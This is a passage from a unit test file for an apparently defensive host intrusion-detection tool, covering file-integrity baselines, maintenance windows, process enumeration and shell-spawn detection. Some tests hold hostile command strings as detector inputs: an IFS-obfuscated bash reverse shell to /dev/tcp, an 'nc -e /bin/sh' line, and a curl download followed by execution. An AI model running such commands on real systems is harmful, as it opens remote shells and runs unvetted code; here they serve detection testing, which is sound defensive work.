                expected_paths = [("app.log", "append_only"), ("main.py", "volatile")]
                self.assertEqual(
                    sorted((Path(p["path"]).name, p["allowed_by"]) for p in report.tolerated_paths),
                    expected_paths,
                )
                self.assertEqual(ais.status()["tolerated_files"], 2)
                # `status` names the tolerated files and their role, from a poller's view.
                self.assertEqual(
                    sorted((Path(p["path"]).name, p["allowed_by"]) for p in ais.status()["tolerated_paths"]),
                    expected_paths,
                )
                self.assertFalse(ais.status()["tolerated_paths_truncated"])
                # Persisted as one row in the state DB, so another process reads it too.
                self.assertTrue(ais.status()["tolerated_known"])

                # The dashboard serves the same list, role included: the panel is not a
                # count without names when a poller asks what the policy allowed.
                srv = create_dashboard_server(ais, host="127.0.0.1", port=0)
                port = srv.server_address[1]
                threading.Thread(target=srv.serve_forever, daemon=True).start()
                try:
                    with urllib.request.urlopen(
                        f"http://127.0.0.1:{port}/api/status", timeout=3
                    ) as response:
                        web = json.loads(response.read().decode("utf-8"))
                    self.assertEqual(web["tolerated_files"], 2)
                    self.assertEqual(
                        sorted(
                            (Path(p["path"]).name, p["allowed_by"], p["change"])
                            for p in web["tolerated_paths"]
                        ),
                        [("app.log", "append_only", "modified"), ("main.py", "volatile", "modified")],
                    )
                    with urllib.request.urlopen(
                        f"http://127.0.0.1:{port}/", timeout=3
                    ) as response:
                        html = response.read().decode("utf-8")
                    self.assertIn('id="authCount"', html)
                    self.assertIn('id="authBody"', html)
                finally:
                    srv.shutdown()
                    srv.server_close()

                # An authorized write leaves a trail, with the paths and their roles, so it
                # is still reconstructable after a restart.
                drift_events = [
                    e
                    for e in ais.memory.recent_events(40)
                    if e["event_type"] == "tolerated_drift_changed"
                ]
                self.assertTrue(drift_events, "a tolerated write must be audited")
                self.assertEqual(drift_events[0]["severity"], "LOW")
                payload = drift_events[0]["payload"]
                self.assertEqual(payload["files"], 2)
                self.assertEqual(payload["reason"], "scan")
                self.assertEqual(
                    sorted((Path(p["path"]).name, p["allowed_by"]) for p in payload["paths"]),
                    expected_paths,
                )
                self.assertEqual(
                    sorted(Path(p).name for p in payload["added"]), ["app.log", "main.py"]
                )
                self.assertEqual(payload["removed"], [])

                # A gauge, not a delta: the tolerated state is still reported next cycle,
                # and an unchanged set must not write another entry.
                again = ais.scan_once()
                self.assertEqual(again.tolerated_files, 2)
                self.assertEqual(
                    len(
                        [
                            e
                            for e in ais.memory.recent_events(40)
                            if e["event_type"] == "tolerated_drift_changed"
                        ]
                    ),
                    len(drift_events),
                    "an unchanged tolerated set is not news",
                )
                self.assertEqual(
                    {
                        Path(s.target).name
                        for s in again.innate_signals
                        if s.severity in ("HIGH", "CRITICAL")
                    },
                    {"service.yaml"},
                )

                # Rewriting the existing bytes of an append-only log is not an append.
                (root / "logs" / "app.log").write_text("forged\n", encoding="utf-8")
                report = ais.scan_once()
                hard = {Path(s.target).name for s in report.innate_signals if s.severity in ("HIGH", "CRITICAL")}
                self.assertIn("app.log", hard)

                # A declared maintenance window tolerates a content change, at LOW only.
                moment = time.time()
                cfg.maintenance_windows = [
                    {"start": moment - 1.0, "end": moment + 60.0, "paths": [str(base / "conf" / "*")]}
                ]
                (root / "conf" / "service.yaml").write_text("port: 7070\n", encoding="utf-8")
                report = ais.scan_once()
                conf = [s for s in report.innate_signals if Path(s.target).name == "service.yaml"]
                self.assertTrue(conf)
                self.assertTrue(all(s.severity == "LOW" for s in conf), [s.severity for s in conf])

                # Permission changes are never relaxed, not even on a volatile path.
                os.chmod(root / "src" / "util.py", 0o755)
                report = ais.scan_once()
                kinds = {s.kind for s in report.innate_signals if Path(s.target).name == "util.py"}
                self.assertTrue(kinds & {"permission_changed", "permission_escalation"}, kinds)

                # A re-train adopts the current state, so the gauge must not inherit the
                # previous baseline's drift.
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                after_train = ais.status()
                self.assertEqual(after_train["tolerated_files"], 0)
                self.assertEqual(after_train["tolerated_paths"], [])
                cleared = [
                    e
                    for e in ais.memory.recent_events(50)
                    if e["event_type"] == "tolerated_drift_changed"
                    and e["payload"].get("reason") == "retrained"
                ]
                self.assertTrue(cleared, "a retrain that discards drift must be recorded")
                self.assertGreater(cleared[0]["payload"]["previous_files"], 0)
            finally:
                ais.close()

    def test_shell_normalization_expands_ifs_and_empty_variables(self) -> None:
        from aegis_immune.innate import normalize_shell_command

        self.assertEqual(
            normalize_shell_command(
                "bash$IFS-i$IFS>&$IFS/dev/t${x}cp/203.0.113.9/4444$IFS0>&1"
            ),
            # `$IFS0` is the undefined variable IFS0, not `$IFS` followed by zero;
            # the split path is still repaired and remains detectable.
            "bash -i >& /dev/tcp/203.0.113.9/4444>&1",
        )
        self.assertEqual(
            normalize_shell_command("n${E}c -${E}e /bin/sh -i"),
            "nc -e /bin/sh -i",
        )
        # A shell does not expand variables inside single quotes.
        self.assertEqual(normalize_shell_command("echo '$IFS $E'"), "echo '$IFS $E'")

    def test_download_execution_correlation_survives_a_cycle(self) -> None:
        from aegis_immune.innate import ProcessRecord

        watchdog = ProcessWatchdog()
        downloaded = ProcessRecord(
            pid=424242,
            cmd="curl -fsSL -o /tmp/aegis_review_payload https://example.invalid/p",
            ppid=1,
            start_time="1",
        )
        executed = ProcessRecord(
            pid=424243,
            cmd="python3 -c pass && /tmp/aegis_review_payload --quiet",
            ppid=1,
            start_time="2",
        )
        first, _ = watchdog.inspect([downloaded])
        self.assertFalse(any(s.kind == "download_then_execute" for s in first))
        second, _ = watchdog.inspect([executed])
        self.assertTrue(any(s.kind == "download_then_execute" for s in second))

    def test_process_records_expose_parent(self) -> None:
        child = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(30)"])
        try:
            time.sleep(0.4)
            record = next(
                (r for r in ProcessWatchdog().list_processes() if r.pid == child.pid), None
            )
            self.assertIsNotNone(record, "spawned child missing from the process table")
            assert record is not None
            self.assertEqual(record.ppid, os.getpid())
            via_ps = next(r for r in (_ps_records([child.pid]) or []) if r.pid == child.pid)
            self.assertEqual(via_ps.ppid, record.ppid)
        finally:
            child.kill()
            child.wait(timeout=10)

    def test_linux_proc_records_parse_parent_and_fall_back_to_comm(self) -> None:
        from aegis_immune.innate import _read_linux_processes

        with tempfile.TemporaryDirectory(prefix="aegis_fake_proc_") as tmp:
            proc = Path(tmp)
            pdir = proc / "4242"
            pdir.mkdir()
            # comm has both a space and a parenthesis; the parser must use the last ')'.
            after_comm = ["S", "41"] + ["0"] * 17 + ["987654"]
            (pdir / "stat").write_text(
                "4242 (web) worker) " + " ".join(after_comm), encoding="utf-8"
            )
            # A directory here makes cmdline unreadable for every user, including root.
            (pdir / "cmdline").mkdir()
            (pdir / "comm").write_text("web) worker\n", encoding="utf-8")
            os.symlink("/usr/bin/web", pdir / "exe")
            (proc / "not-a-pid").mkdir()

            bash_dir = proc / "4343"
            bash_dir.mkdir()
            (bash_dir / "stat").write_text(
                "4343 (bash) " + " ".join(after_comm), encoding="utf-8"
            )
            (bash_dir / "cmdline").write_bytes(b"/bin/bash\x00-c\x00id\x00")

            by_pid = {record.pid: record for record in _read_linux_processes(proc)}

        self.assertEqual(set(by_pid), {4242, 4343})
        record = by_pid[4242]
        self.assertEqual(record.comm, "web) worker")
        self.assertEqual(record.cmd, "web) worker")
        self.assertEqual(record.exe, "/usr/bin/web")
        self.assertEqual(record.ppid, 41)
        self.assertEqual(record.start_time, "987654")
        self.assertEqual(by_pid[4343].cmd, "/bin/bash -c id")
        self.assertEqual(by_pid[4343].comm, "bash")

    def test_topology_snapshot_links_a_real_parent_to_its_child(self) -> None:
        parent = subprocess.Popen(
            ["/bin/sh", "-c", "/bin/bash -c 'while :; do sleep 5; done' & wait"],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            start_new_session=True,
        )
        child: ProcessNode | None = None
        try:
            deadline = time.time() + 5.0
            graph: dict = {}
            while time.time() < deadline:
                graph = CausalTopologyGuard().snapshot_process_tree()
                child = next((n for n in graph.values() if n.ppid == parent.pid), None)
                if child is not None:
                    break
                time.sleep(0.05)
            self.assertIsNotNone(child, "the live table did not link the spawned shell to its parent")
            assert child is not None
            self.assertEqual(child.comm, "bash")
            # The edge is what is being tested; the parent's name is renamed so a rule that
            # expects a web server can match a real parent-child pair on any host.
            graph[parent.pid].comm = "nginx"
            rules = {v.rule for v in CausalTopologyGuard().analyze_graph(graph)}
            self.assertIn("causal_web_or_db_spawning_shell", rules)
        finally:
            if child is not None:
                try:
                    os.kill(child.pid, 9)
                except OSError:
                    pass
            parent.kill()
            parent.wait(timeout=10)

    def test_causal_topology_cases_score_parent_child_edges(self) -> None:
        from aegis_immune.bench.corpus import ALL_CASES
        from aegis_immune.bench.harness import run_case

        for case_id, rule in (
            ("mal_causal_web_spawns_shell", "causal_web_or_db_spawning_shell"),
            ("mal_causal_ephemeral_spawns_shell", "causal_ephemeral_binary_spawning_shell"),
        ):
            case = next(c for c in ALL_CASES if c.case_id == case_id)
            result = run_case(case, detectors=64)
            self.assertEqual(result.error, "")
            self.assertIn(f"causal_topology/{rule}", result.kinds)
            self.assertGreater(result.hard_hits, 0)

    def test_evasion_corpus_is_scored_and_reported(self) -> None:
        from aegis_immune.bench.corpus import ALL_CASES
        from aegis_immune.bench.harness import render_text, run_benchmark

        ids = [c.case_id for c in ALL_CASES if c.evasion]
        self.assertEqual(len(ids), 5, "the evasion corpus is part of the measured set")
        report = run_benchmark(only=ids, detectors=64)
        by_id = {r.case_id: r for r in report.results}
        self.assertEqual(report.metrics["evasion_cases"], 5)
        self.assertEqual(report.metrics["evaded_cases"], 0)
        self.assertEqual(report.metrics["evasion_rate"], 0.0)
        for case_id, result in by_id.items():
            self.assertTrue(result.evasion)
            self.assertGreater(result.hard_hits, 0, f"{case_id} should be caught")
        # They are malicious cases, so the same misses must show up in recall as well.
        self.assertEqual(report.metrics["recall"], 1.0)
        rendered = render_text(report)
        self.assertIn("evasion_rate=0.000 (0/5 evasion cases undetected)", rendered)
        self.assertIn(
            "causal topology (parent-to-child edges over the native process table)", rendered
        )

    def test_watchdog_matches_exe_when_argv_is_empty(self) -> None:
        from aegis_immune.innate import ProcessRecord

        watchdog = ProcessWatchdog()
        record = ProcessRecord(
            pid=424242, cmd="", comm="pkg", exe="/tmp/pkg", start_time="1", ppid=1
        )
        with mock.patch.object(watchdog, "list_processes", return_value=[record]):
            signals, _ = watchdog.inspect()
        self.assertTrue(
            any(s.kind == "tmp_executable" and s.target == "pid:424242" for s in signals),
            "an empty argv must not make the executable invisible",
        )

    @unittest.skipUnless(sys.platform == "darwin", "argc=0 exec is Darwin-specific")
    def test_process_with_no_argv_stays_in_the_snapshot(self) -> None:
        import ctypes

        libc = ctypes.CDLL(None, use_errno=True)
        libc.execve.argtypes = [
            ctypes.c_char_p,
            ctypes.POINTER(ctypes.c_char_p),
            ctypes.POINTER(ctypes.c_char_p),
        ]
        read_end, write_end = os.pipe()
        pid = os.fork()
        if pid == 0:  # pragma: no cover - child replaces itself
            os.close(write_end)
            os.dup2(read_end, 0)
            os.close(read_end)
            empty_argv = (ctypes.c_char_p * 1)(None)
            empty_env = (ctypes.c_char_p * 1)(None)
            libc.execve(b"/bin/cat", empty_argv, empty_env)
            os._exit(9)
        os.close(read_end)
        try:
            record = None
            deadline = time.monotonic() + 5.0
            while time.monotonic() < deadline:
                record = next(
                    (r for r in ProcessWatchdog().list_processes() if r.pid == pid), None
                )
                # Between fork and exec the child still carries this interpreter; wait for
                # the exec to land, then check how its empty argv is represented.
                if record is not None and record.exe == "/bin/cat":
                    break
                time.sleep(0.02)
            self.assertIsNotNone(record, "an argc=0 process vanished from the snapshot")
            assert record is not None
            self.assertEqual(record.exe, "/bin/cat")
            self.assertEqual(record.comm, "cat")
            self.assertEqual(
                record.cmd, "/bin/cat", "empty argv must fall back to the executable path"
            )
            # The ps fallback renders an empty argv as "(cat)"; that must become a name, not
            # a placeholder that hides the record.
            via_ps = [r for r in (_ps_records([pid]) or []) if r.pid == pid]
            self.assertTrue(via_ps)
            self.assertEqual(via_ps[0].comm, "cat")
            self.assertEqual(via_ps[0].cmd, "cat")
        finally:
            try:
                os.kill(pid, 9)
            except OSError:
                pass
            os.close(write_end)
            try:
                os.waitpid(pid, 0)
            except ChildProcessError:
                pass

    def test_ps_full_table_fallback_when_libproc_is_unavailable(self) -> None:
        marker = "aegis_ps_fallback_marker"
        child = subprocess.Popen(
            [sys.executable, "-c", "import time; time.sleep(30)", marker],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            start_new_session=True,
        )
        try:
            # Pretend this is not macOS so the Linux /proc branch is skipped too, and take
            # libproc out of the picture: this is exactly the `ps -eo` fallback path.
            with mock.patch("aegis_immune.innate.platform.system", return_value="SunOS"), mock.patch(
                "aegis_immune.innate._mac_table", return_value=None
            ):
                deadline = time.monotonic() + 5.0
                match = None
                records: list = []
                while time.monotonic() < deadline:
                    records = ProcessWatchdog().list_processes()
                    match = next((r for r in records if r.pid == child.pid), None)
                    if match is not None:
                        break
                    time.sleep(0.02)
            self.assertTrue(records, "the ps -eo fallback returned no processes at all")
            self.assertIsNotNone(match, "the ps fallback did not enumerate the spawned process")
            assert match is not None
            # The command line must survive the fallback intact, or every regex rule that
            # runs on it would see a truncated or empty string.
            self.assertIn(marker, match.cmd)
            self.assertGreaterEqual(match.ppid, 1)
            self.assertTrue(match.comm, "comm must be derived from the ps args column")
            self.assertTrue(match.start_time.isdigit(), match.start_time)
            own = next(r for r in records if r.pid == os.getpid())
            self.assertIn("unittest", own.cmd)
        finally:
            try:
                os.killpg(os.getpgid(child.pid), 9)
            except OSError:
                pass
            try:
                child.wait(timeout=5)
            except subprocess.TimeoutExpired:
                child.kill()

    def test_process_snapshot_agrees_with_identity_and_ps(self) -> None:
        proc = subprocess.Popen(
            [sys.executable, "-c", "import time; time.sleep(30)", "aegis_snapshot_probe"]
        )
        try:
            watchdog = ProcessWatchdog()
            record = None
            deadline = time.time() + 5.0
            while time.time() < deadline and record is None:
                record = next((r for r in watchdog.list_processes() if r.pid == proc.pid), None)
                if record is None:
                    time.sleep(0.05)
            # A freshly spawned interpreter may still be exec'ing its launcher, so argv[0]
            # can legitimately change between two reads. The arguments are stable.
            time.sleep(0.5)
            self.assertIsNotNone(record, "spawned process never appeared in the snapshot")
            assert record is not None
            self.assertIn("aegis_snapshot_probe", record.cmd)

            identity = read_process_identity(proc.pid)
            self.assertIsNotNone(identity)
            assert identity is not None
            # Containment compares these two values; they must be the same units.
            self.assertEqual(record.start_time, identity.start_time)

            # The portable ps path must report the same process, argv and start time.
            fresh = next(r for r in watchdog.list_processes() if r.pid == proc.pid)
            via_ps = [r for r in (_ps_records([proc.pid]) or []) if r.pid == proc.pid]
            self.assertTrue(via_ps)
            self.assertEqual(fresh.cmd.split(" ", 1)[-1], via_ps[0].cmd.split(" ", 1)[-1])
            self.assertEqual(via_ps[0].start_time, fresh.start_time)
        finally:
            proc.kill()
            proc.wait(timeout=10)

    def test_expired_maintenance_window_accepts_its_changes(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_window_") as tmp:
            root = Path(tmp) / "app"
            (root / "conf").mkdir(parents=True)
            (root / "other").mkdir()
            (root / "conf" / "service.yaml").write_text("port: 8080\n", encoding="utf-8")
            (root / "other" / "data.txt").write_text("v1\n", encoding="utf-8")
            base = root.resolve()
            opened = time.time()
            cfg = ImmuneConfig(
                watch_paths=[str(root)],
                state_dir=str(Path(tmp) / "state"),
                posture=Posture.MONITOR,
                deploy_polymorphic_honeymesh=False,
                key_backend="file",
                maintenance_windows=[
                    {"start": opened, "end": opened + 1.5, "paths": [str(base / "conf" / "*")]}
                ],
            )
            ais = AegisImmuneSystem(cfg)
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                (root / "conf" / "service.yaml").write_text("port: 9090\n", encoding="utf-8")

                during_report = ais.scan_once()
                during = [s for s in during_report.innate_signals if Path(s.target).name == "service.yaml"]
                self.assertTrue(during, "the window should still report the change, at LOW")
                self.assertTrue(all(s.severity == "LOW" for s in during), [s.severity for s in during])
                self.assertEqual(during_report.tolerated_files, 1)
                self.assertEqual(ais.status()["tolerated_files"], 1)
                # The window is the reason, not the path's role: say so, and do not
                # report a role that would have refused the change.
                tolerated = {
                    Path(p["path"]).name: p for p in ais.status()["tolerated_paths"]
                }
                self.assertEqual(tolerated["service.yaml"]["allowed_by"], "maintenance_window")
                self.assertNotIn("role", tolerated["service.yaml"])

                time.sleep(1.8)  # the window closes
                after = ais.scan_once()
                # The gauge describes the tolerated state; acceptance must clear it in the
                # same cycle rather than leave last cycle's number on display.
                self.assertEqual(after.tolerated_files, 0)
                self.assertEqual(ais.status()["tolerated_files"], 0)
                self.assertEqual(
                    [s for s in after.innate_signals if Path(s.target).name == "service.yaml"],
                    [],
                    "an expired window must accept its scoped changes, not re-alert",
                )
                self.assertTrue(after.merkle_intact, "accepted state must match the baseline")
                self.assertEqual(
                    [s for s in ais.scan_once().innate_signals if Path(s.target).name == "service.yaml"],
                    [],
                    "acceptance must be recorded once, not re-decided every cycle",
                )
                events = [e["event_type"] for e in ais.memory.recent_events(20)]
                self.assertIn("maintenance_window_closed", events)

                # Outside the window's scope, an ordinary change is still tampering.
                (root / "other" / "data.txt").write_text("v2\n", encoding="utf-8")
                hard = {
                    Path(s.target).name
                    for s in ais.scan_once().innate_signals
                    if s.severity in ("HIGH", "CRITICAL")
                }
                self.assertIn("data.txt", hard)
            finally:
                ais.close()

    @staticmethod
    def _legacy_window_fixture(tmp: str) -> tuple[ImmuneConfig, Path]:
        """A trained-app layout whose only window closed before the engine started."""
        root = Path(tmp) / "app"
        (root / "docs").mkdir(parents=True)
        target = root / "docs" / "notes.md"
        target.write_text("v1\n", encoding="utf-8")
        opened = time.time()
        cfg = ImmuneConfig(
            watch_paths=[str(root)],
            state_dir=str(Path(tmp) / "state"),
            posture=Posture.MONITOR,
            deploy_polymorphic_honeymesh=False,
            key_backend="file",
            maintenance_windows=[
                {
                    "start": opened - 10.0,
                    "end": opened - 2.0,
                    "paths": [str(root.resolve() / "docs" / "*")],
                }
            ],
        )
        return cfg, target

    @staticmethod
    def _resign_without_spent_windows(cfg: ImmuneConfig, master_key: bytes) -> None:
        """Rewrite the signed baseline as a pre-`accepted_windows` writer would."""
        payload = json.loads(cfg.baseline_path.read_text(encoding="utf-8"))
        payload.pop("accepted_windows")
        raw = json.dumps(payload, indent=2, sort_keys=True).encode("utf-8")
        cfg.baseline_path.write_bytes(raw)
        Path(cfg.baseline_sig_path).write_text(
            sign_bytes(master_key, raw), encoding="utf-8"
        )

    def test_baseline_without_spent_windows_accepts_once(self) -> None:
        """A pre-field baseline with no recorded acceptance folds its window once."""
        with tempfile.TemporaryDirectory(prefix="aegis_legacy_window_") as tmp:
            cfg, target = self._legacy_window_fixture(tmp)
            ais = AegisImmuneSystem(cfg)
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                # State the window legitimately produced, still unfolded because this
                # baseline is about to masquerade as one written before the field existed.
                target.write_text("v2\n", encoding="utf-8")
            finally:
                ais.close()

            self._resign_without_spent_windows(cfg, ais._baseline_key)

            migrated = AegisImmuneSystem(cfg)
            try:
                self.assertEqual(migrated.fim.accepted_windows, set())
                first = migrated.scan_once()
                self.assertEqual(
                    [s for s in first.innate_signals if s.severity in ("HIGH", "CRITICAL")],
                    [],
                    "a never-accepted window's state must be accepted, not alerted on",
                )
                persisted = json.loads(cfg.baseline_path.read_text(encoding="utf-8"))
                self.assertTrue(persisted["accepted_windows"])
                self.assertEqual(
                    persisted["accepted_windows"], sorted(migrated.fim.accepted_windows)
                )
            finally:
                migrated.close()

    def test_legacy_baseline_recovers_spent_windows_from_the_audit(self) -> None:
        """A pre-field baseline with a recorded acceptance must not replay it."""
        with tempfile.TemporaryDirectory(prefix="aegis_legacy_spent_") as tmp:
            cfg, target = self._legacy_window_fixture(tmp)
            ais = AegisImmuneSystem(cfg)
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                target.write_text("v2\n", encoding="utf-8")
                first = ais.scan_once()
                self.assertFalse(
                    [s for s in first.innate_signals if s.severity in ("HIGH", "CRITICAL")]
                )
                self.assertTrue(ais.fim.accepted_windows)
            finally:
                ais.close()

            # The state is folded, but the field is absent; the edit after acceptance is
            # not covered and must not be folded by a replay.
            self._resign_without_spent_windows(cfg, ais._baseline_key)
            target.write_text("v3\n", encoding="utf-8")

            migrated = AegisImmuneSystem(cfg)
            try:
                self.assertEqual(
                    len(migrated.fim.accepted_windows),
                    1,
                    "the audit must recover the spent window, not replay it",
                )
                report = migrated.scan_once()
                hard = {
                    Path(str(s.target)).name
                    for s in report.innate_signals
                    if s.severity in ("HIGH", "CRITICAL")
                }
                self.assertIn(
                    "notes.md",
                    hard,
                    "an edit after the accepted window must stay visible",
                )
                self.assertEqual(
                    migrated.memory.count_events("maintenance_window_closed"),
                    1,
                    "the recovered window must not be accepted a second time",
                )
            finally:
                migrated.close()

    def test_window_close_accepts_removals_in_scope_and_keeps_the_audit_entry(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_window_delete_") as tmp:
            root = Path(tmp) / "app"
            (root / "docs").mkdir(parents=True)
            (root / "bin").mkdir()
            (root / "docs" / "notes.md").write_text("release notes\n", encoding="utf-8")
            (root / "bin" / "run.sh").write_text("#!/bin/sh\n", encoding="utf-8")
            base = root.resolve()
            opened = time.time()
            cfg = ImmuneConfig(
                watch_paths=[str(root)],
                state_dir=str(Path(tmp) / "state"),
                posture=Posture.MONITOR,
                deploy_polymorphic_honeymesh=False,
                key_backend="file",
                maintenance_windows=[
                    {"start": opened - 1.0, "end": opened + 1.2, "paths": [str(base / "docs" / "*")]}
                ],
            )

            def named(signals, name):
                return [s for s in signals if Path(str(s.target)).name == name]

            ais = AegisImmuneSystem(cfg)
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                (root / "docs" / "notes.md").unlink()
                # Out of scope: the same deletion outside the window stays tampering.
                (root / "bin" / "run.sh").unlink()

                during = ais.scan_once()
                self.assertEqual(
                    [s.severity for s in named(during.innate_signals, "notes.md")],
                    ["LOW"],
                    "a removal inside a window is reported, just not at HIGH",
                )
                self.assertIn("file_deleted", [s.kind for s in named(during.innate_signals, "run.sh")])

                time.sleep(1.5)  # the window closes
                after = ais.scan_once()
                self.assertEqual(
                    named(after.innate_signals, "notes.md"),
                    [],
                    "a closed window must fold its scoped removals, not re-alert every cycle",
                )
                self.assertIn(
                    "file_deleted",
                    [s.kind for s in named(after.innate_signals, "run.sh")],
                    "out-of-scope removals must keep alerting",
                )
                self.assertEqual(
                    [k for k in ais.fim.baseline if Path(k).name == "notes.md"],
                    [],
                    "the accepted removal must leave the signed baseline",
                )
                self.assertEqual(named(ais.scan_once().innate_signals, "notes.md"), [])

                events = [
                    e for e in ais.memory.recent_events(30)
                    if e["event_type"] == "maintenance_window_closed"
                ]
                self.assertTrue(events, "acceptance must leave an audit entry")
                deleted = [
                    Path(entry["path"]).name
                    for event in events
                    for entry in event["payload"].get("deleted_paths", [])
                ]
                self.assertIn("notes.md", deleted)
                self.assertNotIn("run.sh", deleted)

                # A window-accepted removal is also an accepted deletion: status and
                # restore must not depend on which of the two authorized it.
                self.assertTrue(
                    any(
                        Path(e["path"]).name == "notes.md"
                        for e in after.accepted_deletions
                    ),
                    "the cycle report must name the window-accepted removal",
                )
                accepted_events = [
                    e
                    for e in ais.memory.recent_events(40)
                    if e["event_type"] == "deletion_accepted"
                    and Path(e["payload"]["path"]).name == "notes.md"
                ]
                self.assertTrue(accepted_events)
                self.assertEqual(accepted_events[0]["payload"]["source"], "maintenance_window")
                self.assertTrue(accepted_events[0]["payload"]["sha256"])
                self.assertTrue(
                    any(
                        Path(d["path"]).name == "notes.md"
                        and d["role"] == "maintenance_window"
                        for d in ais.status()["accepted_deletions"]
                    )
                )
                restored = ais.restore_accepted_deletion(str(base / "docs" / "notes.md"))
                self.assertTrue(restored.success, restored.detail)
                self.assertEqual(
                    (root / "docs" / "notes.md").read_text(encoding="utf-8"),
                    "release notes\n",
                )
                self.assertIn(str(base / "docs" / "notes.md"), ais.fim.baseline)
            finally:
                ais.close()

            # The acceptance and the pruned entry live in the signed baseline: a restart
            # must not re-raise the deletion either.
            restarted = AegisImmuneSystem(cfg)
            try:
                cycle = restarted.scan_once()
                self.assertEqual(named(cycle.innate_signals, "notes.md"), [])
            finally:
                restarted.close()

    def test_deletion_roles_accept_removals_only_when_declared(self) -> None:
        for deletion_roles, expect_high in (([ROLE_PRUNABLE], True), (["volatile"], False)):
            with tempfile.TemporaryDirectory(prefix="aegis_delete_role_") as tmp:
                root = Path(tmp) / "app"
                (root / "src").mkdir(parents=True)
                (root / "src" / "gen.py").write_text("x = 1\n", encoding="utf-8")
                base = root.resolve()
                cfg = ImmuneConfig(
                    watch_paths=[str(root)],
                    state_dir=str(Path(tmp) / "state"),
                    posture=Posture.MONITOR,
                    deploy_polymorphic_honeymesh=False,
                    key_backend="file",
                    path_roles={str(base / "src" / "*"): "volatile"},
                    deletion_roles=list(deletion_roles),
                )
                ais = AegisImmuneSystem(cfg)
                try:
                    ais.train(sample_rounds=1, sample_delay_sec=0.0)
                    (root / "src" / "gen.py").unlink()
                    report = ais.scan_once()
                    hard = [
                        s
                        for s in report.innate_signals
                        if Path(str(s.target)).name == "gen.py" and s.severity in ("HIGH", "CRITICAL")
                    ]
                    self.assertEqual(bool(hard), expect_high, deletion_roles)
                    if not expect_high:
                        self.assertEqual(len(report.accepted_deletions), 1)
                        self.assertEqual(report.accepted_deletions[0]["role"], "volatile")
                        events = [
                            e for e in ais.memory.recent_events(20)
                            if e["event_type"] == "deletion_accepted"
                        ]
                        self.assertTrue(any(e["payload"]["role"] == "volatile" for e in events))
                finally:
                    ais.close()

    def test_window_deletion_is_priced_in_recall_and_fpr(self) -> None:
        from aegis_immune.bench.harness import run_benchmark

        report = run_benchmark(
            only=["mal_delete_inside_window", "ben_prune_in_declared_window"], detectors=64
        )
        by_id = {r.case_id: r for r in report.results}
        self.assertEqual(
            by_id["mal_delete_inside_window"].hard_hits,
            0,
            "a removal inside the declared window is authorized, not detected",
        )
        self.assertEqual(by_id["ben_prune_in_declared_window"].hard_hits, 0)
        cost = {c["case_id"]: c for c in report.policy_cost}
        self.assertEqual(cost["mal_delete_inside_window"]["declared_hits"], 0)
        self.assertGreater(
            cost["mal_delete_inside_window"]["policy_removed_hits"],
            0,
            "without the policy the same removal must raise file_deleted",
        )
        # The cost is visible as recall, not hidden: 0/1 declared, 1/1 without the policy.
        self.assertEqual(report.metrics["recall"], 0.0)
        self.assertEqual(report.metrics["recall_without_policy"], 1.0)
        self.assertEqual(report.metrics["false_positive_rate"], 0.0)

    def test_prunable_deletion_is_priced_in_recall_and_fpr(self) -> None:
        from aegis_immune.bench.harness import run_benchmark

        report = run_benchmark(only=["mal_delete_prunable"], detectors=64)
        by_id = {r.case_id: r for r in report.results}
        self.assertEqual(
            by_id["mal_delete_prunable"].hard_hits,
            0,
            "a removal on a prunable path is authorized, not detected",
        )
        cost = {c["case_id"]: c for c in report.policy_cost}
        self.assertEqual(cost["mal_delete_prunable"]["declared_hits"], 0)
        self.assertGreater(
            cost["mal_delete_prunable"]["policy_removed_hits"],
            0,
            "without the role the same removal must raise file_deleted",
        )
        self.assertEqual(report.metrics["recall"], 0.0)
        self.assertEqual(report.metrics["recall_without_policy"], 1.0)

    def test_relative_window_glob_is_anchored_to_the_watch_root(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_window_relative_") as tmp:
            root = Path(tmp) / "app"
            (root / "docs").mkdir(parents=True)
            (root / "other").mkdir()
            (root / "docs" / "notes.md").write_text("notes\n", encoding="utf-8")
            (root / "docs" / "guide.md").write_text("v1\n", encoding="utf-8")
            (root / "other" / "data.txt").write_text("v1\n", encoding="utf-8")
            opened = time.time()
            cfg = ImmuneConfig(
                watch_paths=[str(root)],
                state_dir=str(Path(tmp) / "state"),
                posture=Posture.MONITOR,
                deploy_polymorphic_honeymesh=False,
                key_backend="file",
                # The CLI's documented spelling, relative to the watch root.
                maintenance_windows=[
                    {"start": opened - 5.0, "end": opened - 1.0, "paths": ["docs/*"]}
                ],
            )
            self.assertTrue(
                all(os.path.isabs(scope) for scope in cfg.maintenance_windows[0]["paths"]),
                "a relative window glob must be anchored before matching absolute paths",
            )
            ais = AegisImmuneSystem(cfg)
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                (root / "docs" / "notes.md").unlink()
                (root / "docs" / "guide.md").write_text("v2\n", encoding="utf-8")
                (root / "other" / "data.txt").write_text("v2\n", encoding="utf-8")
                report = ais.scan_once()
                hard = {
                    Path(str(s.target)).name
                    for s in report.innate_signals
                    if s.severity in ("HIGH", "CRITICAL")
                }
                self.assertNotIn("notes.md", hard, "a relative window must accept scoped removals")
                self.assertNotIn("guide.md", hard, "a relative window must accept scoped edits")
                self.assertIn("data.txt", hard, "outside the window's scope is still tampering")
            finally:
                ais.close()

    def test_accepted_window_does_not_reopen_after_a_restart(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_window_restart_") as tmp:
            root = Path(tmp) / "app"
            (root / "conf").mkdir(parents=True)
            (root / "conf" / "service.yaml").write_text("port: 8080\n", encoding="utf-8")
            base = root.resolve()
            opened = time.time()

            def make_cfg() -> ImmuneConfig:
                return ImmuneConfig(
                    watch_paths=[str(root)],
                    state_dir=str(Path(tmp) / "state"),
                    posture=Posture.MONITOR,
                    deploy_polymorphic_honeymesh=False,
                    key_backend="file",
                    maintenance_windows=[
                        {
                            "start": opened,
                            "end": opened + 1.5,
                            "paths": [str(base / "conf" / "*")],
                        }
                    ],
                )

            ais = AegisImmuneSystem(make_cfg())
            try:
